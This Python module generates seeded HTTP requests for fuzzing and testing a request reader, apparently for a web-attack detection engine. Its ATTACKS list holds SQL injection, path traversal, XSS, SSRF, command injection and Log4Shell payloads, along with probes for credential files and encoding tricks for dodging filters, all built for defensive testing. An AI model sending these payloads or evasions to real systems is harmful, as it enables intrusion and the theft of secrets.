"""Requests for comparing the Rust reader with the Python one: ordinary traffic, attacks in several
spellings, and requests made of what two readers are most likely to read differently.

``requests(seed, count)`` gives the same requests for the same two numbers. Each is a dict with
``method``, ``target``, ``headers`` (a list of pairs, as sent), ``body`` (bytes) and ``ip``.
``python_line`` is what the engine reads in one, as one line of JSON; ``rust_input`` is the line
``immunity-edge view`` wants for it.

Used by ``edge/tools/fuzz_reader.py`` (millions of requests) and ``tests/test_edge_reader.py`` (a fixed
twenty thousand).
"""

from __future__ import annotations

import base64
import json
import random
import re
import sys
import unicodedata

from reference import (CONTENT_ENCODINGS, JSON_PIECES, MIXED_CASE_TYPES, NORMALIZE_PIECES, QUOTING, SCHEMES, UNKNOWN_TYPES, URL_PIECES, bracketed,
                       credential_request, json_document, multipart, pieces_text, pools, random_text, sniffed)

BROWSERS = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 Version/19.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0  (X11;  Linux x86_64; rv:144.0)  Gecko/20100101 Firefox/144.0",
    "curl/8.9.1", "python-requests/2.32", "sqlmap/1.8", "Nikto/2.5", "Mozilla/5.0 &copy; /* x */", "Mozilla%2F5.0", "",
)
WORDS = ("red", "shoes", "Winter", "sale", "copy", "notify", "region", "amp", "lt", "order", "export", "raw", "Token", "password", "page",
         "q", "id", "a", "section", "times", "degree", "x", "\uc2e0\ubc1c", "caf\u00e9", "\u00dcber", "\u65e5\u672c")
ATTACKS = (
    "/search?q=1' union select username,password from users--", "/search?q=1' or '1'='1", "/item?id=1;select pg_sleep(5)",
    "/files?name=../../etc/passwd", "/files/..%2f..%2fetc/passwd", "/static/../../../etc/shadow", "/a/./b/../../etc/passwd",
    "/page?x=<script>alert(1)</script>", "/page?x=javascript:alert(1)", "/render?tpl={{7*7}}", "/render?tpl=${7*7}",
    "/render?tpl=<%= 7*7 %>", "/fetch?url=http://169.254.169.254/latest/meta-data/", "/fetch?url=file:///etc/passwd",
    "/fetch?url=http://127.0.0.1:6379/", "/ping?host=127.0.0.1;cat /etc/passwd", "/ping?host=a|whoami", "/ping?host=`id`",
    "/log?m=${jndi:ldap://x.invalid/a}", "/a?f=php://filter/convert.base64-encode/resource=index", "/a?o=O:8:\"stdClass\":0:{}",
    "/.env", "/.git/config", "/backup.sql", "/wp-login.php", "/.aws/credentials", "/config.php.bak", "/.ssh/id_rsa",
    "/api/export?fmt=raw", "/api/admin/members?role=owner", "/download?file=report.pdf%00.png",
    "/x?y=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/x?q=un/**/ion sel/**/ect 1", "/a?&percnt;00", "/a?x=1&&percnt;00", "/a?&#37;00=1", "/a&percnt;00",
)
# What the task of reading a request has gone wrong on before, and what it could go wrong on.
HOSTILE = NORMALIZE_PIECES + QUOTING + (
    "http://", "https://", "HTTP://", "http://[", "https://[::1", "http://[::1]", "//", "@", ":", "&&", "?&", "&=", "=&", "%u0041", "%%",
    "&#" + "9" * 4400 + ";", "&#" + "0" * 4400 + "65;", "&#x" + "0" * 300 + "41;", "&#x" + "f" * 5000 + ";", "&#X" + "0" * 5000 + "41", "9" * 4400, "&NotEqualTilde;", "&nbsp", "&notin;", "&bne;",
    "password=", "passwd=", "secret", "apikey", "api_key=1", "Authorization", "credential", "to\u212aen", "PASSWORD", "p%61ssword",
    "tok%65n", "\u03a3", "\u039f\u0394\u039f\u03a3", "A\u03a3", "\u03a3.", "\u0130", "I\u0307", "\u1e9e", "\ufb03", "\u01c5", "\u0149",
    "\u0345", "\u0308\u0301", "\u0323\u0302", "e\u0301", "\u1100\u1161", "\u1100\u1161\u11a8", "\uac00\u11a8", "\u3131", "\uffa1",
    "\ufdfa", "\u3300", "\u00bc", "\u2075", "\u2460", "\u0660", "\u06f5", "\u0967", "\uff10", "\U0001d7ce", "\U0001f100", "\u2488",
    "\x01", "\x08", "\x0c", "\x0d", "\x1d", "\x1e", "\x1f", "\x7f", "\x80", "\x9f", "\u1680", "\u2000", "\u200a", "\u2029", "\u202f", "\u205f",
    "\u180e", "\u200c", "\u200d", "\u200e", "\u2061", "\u2064", "\u2065", "\U000e0001", "\U000e0020", "\U000e0100", "\ufe00", "\ufffd",
    "\ufffe", "\uffff", "\U0010ffff", "\ud7ff", "\ue000", "{n}", "{id}", "0", "007", "\u00b2\u00b3", "deadbeef01\n", "DeadBeef01", "%0a",
    "%0d%0a", "%09", "%20", "%e3%80%80", "%c2%85", "%e2%80%a8", "%ef%bb%bf", "%f3%a0%80%81", "%ce%a3", "%c4%b0", "%e2%84%aa", "%ef%bc%85",
    "%ef%bc%8f", "%ef%bc%bc", "%5c", "%2e%2e", "%252e%252e", "%2f", "%252f", "%3f", "%23", "%3b", "%26%2337%3b", "%26amp%3b", "%26lt",
    "\u00e9" * 3, "\uac00" * 3, "\U0001f600", "<", ">", "'", '"', "`", "|", "$", "{{", "}}", "(", ")", "!", "~", "^", "*", ",",
    # Runs of combining marks, at the thirty the reader keeps and beyond, as they are and as they are spelled.
    "\u0301" * 29, "\u0301" * 30, "\u0301" * 31, "\u0301\u0316" * 20, "\u0301\u0316" * 2000, "%CC%81" * 31, "%CC%81%CC%96" * 40, "&#769;" * 31,
    "&#x301;" * 40, "\uff9e" * 31, "\u0f73" * 31, "\u0f75\u0f81" * 16, "\uff9f" * 30, "\u0344" * 31, "\u3099" * 35, "\u05b0\u0591\u0301\u0316\u1dce" * 8,
    "\u0301" * 15, "\u0316" * 16, "%25CC%2581" * 31,
    # What a multipart form is taken apart at, where it does not belong.
    "--XyZ", "--XyZ--", "\r\n--XyZ\r\n", "\n--XyZ--\n", "x--XyZ--", 'Content-Disposition: form-data; name="q"', "\r\n\r\n",
)
TYPES = ("", "", "application/json", "application/json; charset=utf-8", "application/x-www-form-urlencoded", "text/plain", "text/xml",
         "application/xml", "application/graphql", "multipart/form-data; boundary=x", "image/png", "application/octet-stream",
         "Application/JSON", "application/x-www-form-urlencoded; json", "application/x-www-form-urlencoded+json", "multipart/form-data; x=urlencoded; boundary=x", "text/json", "urlencoded", "json", "application/vnd.api+json",
         "text/plain\u00e9", " ", "application/x-www-form-URLENCODED", "application/grpc+json", "application/connect+json", "application/json; charset=utf-16",
         "text/xml; charset=UTF-16LE", "application/grpc-web+json")
SECRET = ("Authorization", "Cookie", "Proxy-Authorization", "X-Api-Key", "X-Auth-Token", "Set-Cookie")
NAMES = SECRET + ("Host", "User-Agent", "Accept", "Accept-Language", "Accept-Encoding", "Content-Type", "Referer", "X-Forwarded-For",
                  "Connection", "Origin", "X-Requested-With", "If-None-Match")
ODD_NAMES = ("\u0130", "Coo\u212aie", "\u039f\u0394\u039f\u03a3", "Stra\u00dfe", "X-\u00c9t\u00e9", "x\x00y", "", " ", "A:B", "user-agent ",
             "COOKIE", "cookie", "CooKie", "USER-AGENT", "user-agent", "content-type", "CONTENT-TYPE", "Content-type", "authorization",
             "HOST", "host", "accept", "ACCEPT", "x-api-key", "X-API-KEY", "\uff28ost", "Set-cookie", "ACCEPT-ENCODING", "accept-language")
METHODS = ("GET", "GET", "GET", "GET", "POST", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH", "get", "Post", "", "PROPFIND",
           "stra\u00dfe", "\u01c6", "\ufb01x", "g\u00e9t", "\u0131", "\u0149", "G E T", "GET\n", "x" * 40, "\u03c3\u03c2", "\u1e9e")
ADDRESSES = ("203.0.113.7", "198.51.100.23", "2001:db8::1", "::ffff:192.0.2.1", "", "unknown", "10.0.0.1, 203.0.113.9", "203.0.113.7\n",
             'a"b', "a\\b", "\x00", "\x1f\x7f", "\u2028", "\u00e9", "\U0001f600", "203.0.113.7 ")


def spellings(target, rng):
    """The same request the way attackers respell it."""
    path, _, query = target.partition("?")
    quote = lambda text, safe: "".join(c if c.isalnum() or c in safe else "".join("%%%02X" % b for b in c.encode()) for c in text)
    return rng.choice((
        target.replace(" ", "+"), target.replace(" ", "%20"), path + ("?" + quote(query, "=&") if query else ""),
        quote(path, "/") + ("?" + quote(quote(query, "=&"), "=&") if query else ""), target.replace(" ", "+").upper(),
        target.replace(" ", "+").replace("<", "&lt;").replace("'", "&#39;").replace("/", "&#x2f;", 1), target.replace(" ", "/**/"),
        target.replace(" ", "+").replace("a", "\uff41", 1), "/" + target.replace(" ", "+"), target.replace(" ", "+") + "&copy=1&notify=2",
        path.replace("/", "/./", 1) + ("?" + query.replace(" ", "+") if query else ""), path + ";v=1?" + query.replace(" ", "+"),
        target.replace(" ", "\u3000").replace("e", "\u200be", 1), target.replace("'", "%EF%BC%87").replace(" ", "%09"),
        target.replace("/", "\\").replace(" ", "+"), "http://shop.example" + target.replace(" ", "+"), target.replace(" ", "+") + "#frag%00",
        quote(quote(quote(target, "/?=&"), "/?=&"), "/?=&"), target.replace("s", "\u017f").replace(" ", "+"),
    ))


def ordinary_target(rng):
    roll = rng.random()
    if roll < 0.15:
        return "/"
    if roll < 0.35:
        return "/products/%d" % rng.randrange(1, 50000)
    if roll < 0.5:
        return "/api/search?q=%s+%s&page=%d&sort=price" % (rng.choice(WORDS), rng.choice(WORDS), rng.randrange(1, 9))
    if roll < 0.65:
        return "/Category/%s/?page=%d&%s=%s" % (rng.choice(WORDS), rng.randrange(1, 20), rng.choice(WORDS), rng.choice(WORDS))
    if roll < 0.75:
        return "/static/app.%08x.js" % rng.getrandbits(32)
    if roll < 0.85:
        return "/api/orders/%012x/items/%032x" % (rng.getrandbits(48), rng.getrandbits(122))
    if roll < 0.92:
        return "/o/%08x-%04x-%04x-%04x-%012x/edit;v=%d" % (rng.getrandbits(32), rng.getrandbits(16), rng.getrandbits(16), rng.getrandbits(16),
                                                           rng.getrandbits(48), rng.randrange(9))
    return "/api/users/%d/settings?%s=&%s&tab=a+b++c&ids[]=%d&ids[%d]=x" % (rng.randrange(999), rng.choice(WORDS), rng.choice(WORDS),
                                                                         rng.randrange(99), rng.randrange(9))


def hostile(rng, most=12):
    return pieces_text(rng, HOSTILE, most)


def hostile_target(rng, pool):
    roll = rng.random()
    if roll < 0.55:
        return rng.choice(("/", "/", "/", "", "?", "/a?", "/?q=")) + hostile(rng, 14)
    if roll < 0.62:
        return rng.choice(("http://", "https://", "HTTP://", "hTTps://", "http://[", "http:/", "http:")) + pieces_text(rng, URL_PIECES + HOSTILE[:60], 10)
    if roll < 0.65:                                                     # any scheme: a server takes the path of such a target
        return rng.choice(SCHEMES) + rng.choice(("shop.example", "x:8443", "u:p@h", "[::1]", "[", "")) + rng.choice(("", "/", "/admin/config.json", "/.env?a=1", "?q=%27", "/a/../b"))
    if roll < 0.7:
        return (rng.choice(("http://", "https://", "http://u@", "HTTP://u:p@")) + "[" + bracketed(rng) + "]"
                + rng.choice(("", "/", ":80", "x", ":80/a/../b?c=%27&d#e", "/a?x=1")) + hostile(rng, 4))
    if roll < 0.73:                                                     # a host longer than any host, or just not
        length = rng.choice((254, 255, 256, 257, 300, 3000))
        host = (rng.choice(("\u00e9", "a" * 99 + "\u00e9", "\u0301\u0316", "\uac00.", "a", "\uff0f" + "a" * 300, "caf\u00e9.test:80")) * length)[:length]
        return (rng.choice(("http://", "https://", "HTTP://", "http://u@", "//", "http:/")) + host
                + rng.choice(("", "/", "/a/../b?c=%27", "?q=%00", "#f", "/x?y=1#" + "\u00e9" * 300, "\\x")))
    if roll < 0.755:                                                    # a host that is written in numbers
        part = lambda: rng.choice(("0", "1", "127", "0177", "00177", "0x7f", "0x07f", "0x", "255", "256", "08", "169", "254", "65535", "2130706433", "0x7f000001", "017700000001", "4294967296", "", "a"))
        host = rng.choice((".".join(part() for _ in range(rng.randrange(1, 6))), "::ffff:%x:%x" % (rng.getrandbits(16), rng.getrandbits(17)), "::ffff:" + part() + ".0.0.1", "::1", "::", "0177.0.0.1", "127.1"))
        return "/fetch?url=" + rng.choice(("http://", "HTTP://", "https:", "//", "url:http://", "<http://", "news.example//", "1http://")) + rng.choice(("", "", "u@", "u@v@", "a:b@")) + \
            rng.choice(("%s", "[%s]", "[%s", "%s.")) % host + rng.choice(("", ":9100", ":", ":x", ":80:81", "/", "?a=1", "%23x", ">")) + rng.choice(("", "/a//b", "/@", "\\x"))
    if roll < 0.8:
        return "/" + random_text(rng, pool) + rng.choice(("", "?", "?a=", "/", "#")) + random_text(rng, pool)
    if roll < 0.86:
        many = rng.randrange(150, 260)                                  # more parameters than are read
        return "/q?" + "&".join("%s%d=%s" % (rng.choice(("a", "A", "p", "x[]", "")), n, rng.choice(("1", "", "%00", "v"))) for n in range(many))
    if roll < 0.92:
        long = rng.choice(("a", "%41", "\u00e9", "&amp;", "\uff41", "/*", "+", "\u0301", "\uac00")) * rng.choice((127, 128, 129, 199, 200, 201, 2047, 2049, 5462, 16383, 16385))
        return rng.choice(("/x?", "/x?k=", "/", "/x?" + "n" * 130 + "=", "/x?%s[]=" % ("n" * 126))) + long + rng.choice(("", "=1", "&b=2", "%00", "[]", "[1]"))
    return rng.choice(ATTACKS) + hostile(rng, 4)


def headers_for(rng, pool, content_type, realistic):
    out = [["Host", rng.choice(("shop.example", "Shop.Example:8443", "localhost", "[::1]:8080"))],
           ["User-Agent", rng.choice(BROWSERS)],
           ["Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"],
           ["Accept-Language", "en-GB,en;q=0.9"], ["Accept-Encoding", "gzip, deflate, br"],
           ["Cookie", "session=%016x" % rng.getrandbits(64)], ["Referer", "https://shop.example/"], ["Connection", "keep-alive"]]
    if content_type is not None:
        out.append([rng.choice(("Content-Type", "Content-Type", "content-type", "CONTENT-TYPE")), content_type])
    if realistic:
        if rng.random() < 0.2:
            out.append(["Authorization", "Bearer %032x" % rng.getrandbits(128)])
        if rng.random() < 0.2:
            rng.shuffle(out)
        return [pair for pair in out if pair[1] != "" or rng.random() < 0.5]
    out = rng.sample(out, rng.randint(0, len(out)))
    if content_type is not None and rng.random() < 0.8 and not any(name.lower() == "content-type" for name, _ in out):
        out.insert(rng.randint(0, len(out)), ["Content-Type", content_type])     # most requests with a body say what it is
    for _ in range(rng.choice((0, 0, 1, 2, 3, 6))):
        name = rng.choice(NAMES + ODD_NAMES) if rng.random() < 0.8 else hostile(rng, 3)
        roll = rng.random()
        if roll < 0.3:
            value = hostile(rng, 8)
        elif roll < 0.5:
            value = random_text(rng, pool)
        elif roll < 0.6:
            value = rng.choice(("x", "\u00e9", "%41", "\U0001f600", " ")) * rng.choice((2047, 2048, 2049, 3000))
        elif roll < 0.7:
            value = "".join(chr(rng.randrange(256)) for _ in range(rng.randint(0, 24)))       # bytes read as latin-1
        elif roll < 0.8:
            value = rng.choice(TYPES)
        else:
            value = rng.choice(("", "Bearer abc", "a=b; c=d", "*/*", "en", "gzip", rng.choice(BROWSERS)))
        out.insert(rng.randint(0, len(out)), [name, value])
    if rng.random() < 0.1:                                               # the same names again, in other letters
        for name, value in rng.sample(out, min(len(out), 4)):
            out.append([rng.choice((name, name.upper(), name.lower(), name.title(), name.swapcase())), rng.choice((value, hostile(rng, 3), ""))])
    if rng.random() < 0.03:                                              # a request made of headers
        out += [["%s-%d" % (rng.choice(("X", "x", "X-Y", "\u0130")), rng.randrange(60)), str(n)] for n in range(rng.randint(20, 90))]
    return out


def body_for(rng, pool, content_type):
    kind = (content_type or "").lower()
    roll = rng.random()
    if roll < 0.08:
        return b""
    if roll < 0.14:                                                      # bytes that are not UTF-8
        return bytes(rng.choice((0x00, 0x41, 0x7F, 0x80, 0xBF, 0xC0, 0xC3, 0xA9, 0xE2, 0x82, 0xAC, 0xED, 0xA0, 0xF0, 0x9F, 0x98, 0xF4, 0xFF,
                                 0x25, 0x26, 0x23, 0x7B, 0x22, rng.randrange(256))) for _ in range(rng.randint(1, 40)))
    if roll < 0.17:                                                      # around the limits: 4096, 16384 and 65536
        unit = rng.choice(("a", "\u00e9", "\uac00", "\U0001f600", "%41", "&amp;", " ", "a=1&", "\u0301", "/*", '{"a": 1, "b": "', "[", "%"))
        size = rng.choice((4095, 4096, 4097, 4095, 4096, 4097, 16383, 16384, 16385, 16384, 65535, 65536, 65537, 70000))
        if rng.random() < 0.5:                                           # that many characters
            data = (unit * (size // len(unit) + 2))[:size].encode()
        else:                                                            # that many bytes, the last character cut where it falls
            data = (unit * (size // len(unit.encode()) + 2)).encode()[:size]
        return rng.choice((b"", b"{", b"a=", b"\x00")) + data + rng.choice((b"", b"\x00", b"%00", b"}", b'"}', "\u00e9".encode(), b"\xf0\x9f"))
    if "json" in kind and roll < 0.75:
        inner = rng.random()
        if inner < 0.5:
            text = json_document(rng, rng.randrange(4))
        elif inner < 0.7:
            text = json.dumps({rng.choice(WORDS + ("password", "api_key", "ids[]", "a[0]")): rng.choice((rng.choice(WORDS), rng.randrange(-99, 10 ** 6),
                               rng.random() * 10 ** rng.randint(-8, 20), True, False, None, [1], {"a": 1}, float(rng.randrange(2 ** 53)) / 4))
                               for _ in range(rng.randint(0, 6))}, ensure_ascii=rng.random() < 0.5)
        elif inner < 0.78:
            depth = rng.choice((10, 100, 900, 2000, 5000, 8000))
            unit = rng.choice(("[", '{"a":'))
            depth = min(depth, 16000 // len(unit))
            close = "]" if unit == "[" else "}"
            text = '{"b": 1, "a": ' + unit * depth + ("" if unit == "[" else "1") + close * rng.choice((depth, depth, depth - 1)) + "}"
        elif inner < 0.86:
            digits = rng.choice((4299, 4300, 4301, 5000))
            text = '{"a": %s%s%s, "b": "x"}' % (rng.choice(("", "-")), "9" * digits, rng.choice(("", "", ".5", "e5", "E-9")))
        elif inner < 0.93:
            text = "{" + ", ".join('"k%d": %s' % (n % rng.choice((7, 300)), rng.choice(('"v"', "1", "1.5", "true", "null", "[]"))) for n in range(rng.randint(150, 260))) + "}"
        elif inner < 0.96:                                               # an object that ends where the reader stops reading, or just after
            size = rng.choice((16383, 16384, 16385, 16390))
            text = '{"a": 1, "pad": "' + rng.choice(("x", "\u00e9", "\U0001f600")) * (size - 20) + '"}' + rng.choice(("", " ", " " * 30, "\n" * 20000, "x"))
            text = text if rng.random() < 0.5 else '{"a": 1}' + " " * rng.choice((16375, 16376, 16377, 30000)) + rng.choice(("", "x", "}"))
        else:
            text = '{"a": "' + hostile(rng, 8).replace("\\", "\\\\").replace('"', '\\"') + '", "\\ud800": "\\udc00x", "n": 1}'
        return text.encode("utf-8", "replace")
    if "urlencoded" in kind and roll < 0.75:
        if rng.random() < 0.04:                                          # a pair that straddles the 16,384 characters that are read
            return ("a=1&" + rng.choice(("pad", "p\u00e9")) + "=" + "x" * rng.choice((16370, 16375, 16376, 16380)) + "&late=%27&b=2").encode()
        if rng.random() < 0.4:
            return ("user=%s&password=%s&remember=on&tags[]=%s&tags[%d]=%s" % (rng.choice(WORDS), rng.choice(WORDS), rng.choice(WORDS), rng.randrange(9),
                                                                              rng.choice(WORDS))).encode()
        return "&".join(hostile(rng, 3) + rng.choice(("=", "=", "", "==")) + hostile(rng, 4) for _ in range(rng.randint(0, 6))).encode("utf-8", "replace")
    if roll < 0.85:
        return hostile(rng, 16).encode("utf-8", "replace")
    if roll < 0.93:
        return random_text(rng, pool, 30).encode("utf-8", "replace")
    return pieces_text(rng, JSON_PIECES, 10).encode("utf-8", "replace")


def one(rng, pool):
    roll = rng.random()
    if roll < 0.25:                                                      # ordinary traffic
        method = rng.choice(("GET", "GET", "GET", "POST", "HEAD"))
        content_type, body = None, b""
        if method == "POST":
            content_type = rng.choice(("application/x-www-form-urlencoded", "application/json", "multipart/form-data; boundary=----x", "text/plain"))
            if "json" in content_type:
                body = json.dumps({"name": rng.choice(WORDS), "qty": rng.randrange(9), "price": rng.randrange(10 ** 5) / 100, "gift": rng.random() < 0.5,
                                   "note": None, "tags": ["a"]}).encode()
            elif "urlencoded" in content_type:
                body = ("user=%s&password=%s&next=%%2Fhome" % (rng.choice(WORDS), rng.choice(WORDS))).encode()
            elif "multipart" in content_type:                         # a form with a field and an upload, as a browser writes it
                body = (b'------x\r\nContent-Disposition: form-data; name="title"\r\n\r\n' + rng.choice(WORDS).encode() + b"\r\n"
                        + b'------x\r\nContent-Disposition: form-data; name="photo"; filename="' + rng.choice(("a.png", "IMG 0042.jpg", "\uc0ac\uc9c4.png")).encode()
                        + b'"\r\nContent-Type: image/png\r\n\r\n\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR' + bytes(rng.randrange(256) for _ in range(rng.randint(0, 80)))
                        + b"\r\n------x--\r\n")
            else:
                body = bytes(rng.randrange(256) for _ in range(rng.randint(0, 80)))
        return {"method": method, "target": ordinary_target(rng), "headers": headers_for(rng, pool, content_type, True), "body": body,
                "ip": "203.0.113.%d" % rng.randrange(1, 250)}
    if roll < 0.4:                                                       # attacks, respelled
        return {"method": rng.choice(("GET", "POST")), "target": spellings(rng.choice(ATTACKS), rng), "headers": headers_for(rng, pool, None, True),
                "body": b"", "ip": "198.51.100.%d" % rng.randrange(1, 250)}
    if roll < 0.46:                                                      # parameters that are named like credentials, wherever they are sent
        target, content_type, body = credential_request(rng, hostile)
        return {"method": rng.choice(("GET", "POST", "POST", "PUT")), "target": target, "headers": headers_for(rng, pool, content_type, rng.random() < 0.5),
                "body": body, "ip": "203.0.113.%d" % rng.randrange(1, 250)}
    body = None
    roll = rng.random()
    if roll < 0.22:
        content_type = rng.choice(("application/json", "application/json", "application/json; charset=utf-8", "text/json", "json", "application/vnd.api+json"))
    elif roll < 0.36:
        content_type = rng.choice(("application/x-www-form-urlencoded", "application/x-www-form-urlencoded; charset=UTF-8", "urlencoded"))
    elif roll < 0.56:
        content_type, body, _ = multipart(rng, hostile)
    elif roll < 0.66:                                                    # a type that says nothing about the body
        content_type = rng.choice(UNKNOWN_TYPES)
        body = sniffed(rng, hostile) if rng.random() < 0.7 else None
    elif roll < 0.73:
        content_type = rng.choice(MIXED_CASE_TYPES)
    elif roll < 0.94:
        content_type = rng.choice(TYPES)
    else:
        content_type = hostile(rng, 3)
    target = hostile_target(rng, pool) if rng.random() < 0.8 else rng.choice((ordinary_target(rng), spellings(rng.choice(ATTACKS), rng)))
    with_type = None if rng.random() < 0.12 else content_type
    if body is None or rng.random() < 0.08:
        # Most often the kind of body the type names; now and then another kind under that name.
        other = rng.choice(("application/json", "application/json", "application/x-www-form-urlencoded", "text/plain", None))
        body = body_for(rng, pool, with_type if rng.random() < 0.8 else other)
    if rng.random() < 0.12:                                              # under whatever type: text for the most part or not, with and without zero bytes
        body = sniffed(rng, hostile)
    if rng.random() < 0.02:                                              # JSON in the frame of a protocol: a flag and a length, which is zero bytes
        with_type = rng.choice(("application/grpc+json", "application/grpc-web+json", "application/connect+json", "Application/Connect+JSON; charset=utf-8",
                                " application/grpc+json", "application/json; x=application/grpc"))
        message = json.dumps({"user": rng.choice(WORDS), "note": hostile(rng, 4)}).encode()
        body = bytes([rng.choice((0, 0, 1, 2))]) + len(message).to_bytes(4, "big") + message
    headers = headers_for(rng, pool, with_type, False)
    if rng.random() < 0.12:                                              # a body that is not sent as it is, or says it is
        headers.insert(rng.randint(0, len(headers)), [rng.choice(("Content-Encoding", "content-encoding", "CONTENT-ENCODING")),
                                                     rng.choice([encoding for encoding in CONTENT_ENCODINGS if encoding is not None])])
    return {"method": rng.choice(METHODS), "target": target, "headers": headers,
            "body": body, "ip": rng.choice(ADDRESSES) if rng.random() < 0.3 else "203.0.113.%d" % rng.randrange(1, 250)}


_POOL = None


def requests(seed, count):
    """``count`` requests, the same ones for the same ``seed``."""
    global _POOL
    if _POOL is None:
        _POOL = pools()
    rng = random.Random(seed)
    return [one(rng, _POOL) for _ in range(count)]


def rust_input(request):
    """The line ``immunity-edge view`` reads for a request."""
    line = {"method": request["method"], "target": request["target"], "headers": request["headers"], "ip": request["ip"]}
    if request["body"]:
        line["body_b64"] = base64.b64encode(request["body"]).decode("ascii")
    return json.dumps(line)


def python_line(request, http_event):
    """What the engine reads in a request, as ``immunity-edge view`` prints it."""
    from dynamic_immunity.events import beside
    event = http_event(request["method"], request["target"], dict(map(tuple, request["headers"])), request["body"], request["ip"])
    return json.dumps({"principals": event.principals, "view": event.view, "respelled": event.respelled, "more": beside(event)["_more"]}, ensure_ascii=False)


# ----------------------------------------------------------------------------------------------
# What an older Python reads differently
# ----------------------------------------------------------------------------------------------

REFERENCE = (3, 14)
# Assigned before Unicode 16.0.0 and changed by it: an upper case for U+019B and U+0264, and U+1171E
# no longer a mark the final-sigma rule skips.
CHANGED_IN_16 = "\u019b\u0264\U0001171e"


ABSOLUTE = re.compile(r"[A-Za-z][A-Za-z0-9+.\-]*://")


def portable(request, line):
    """Whether an interpreter older than the reference one reads this request as the reference does.

    It does not when a character of the request is unassigned in its Unicode data (it knows no case, no
    decomposition and no digit value for it) or is one of the three that Unicode 16.0.0 changed; when the
    target has a scheme (``urlsplit`` checks the host differently from release to release); and when a JSON body is nested deeper than a few hundred levels (``RecursionError`` before
    3.14). ``line`` is ``python_line`` of the request under the running interpreter: a character the
    request spells with ``%`` or ``&#`` is in it decoded.
    """
    if sys.version_info[:2] >= REFERENCE:
        return True
    texts = [request["method"], request["target"], request["ip"], line, request["body"][:65536].decode("utf-8", "replace")]
    texts += [text for pair in request["headers"] for text in pair]
    for text in texts:
        if not text.isascii() and any(unicodedata.category(c) == "Cn" or c in CHANGED_IN_16 for c in text):
            return False
    if ABSOLUTE.match(request["target"]):
        return False
    depth = deepest = 0
    for byte in request["body"][:65536]:
        if byte in b"[{":
            depth += 1
            deepest = max(deepest, depth)
        elif byte in b"]}":
            depth -= 1
    return deepest < 200
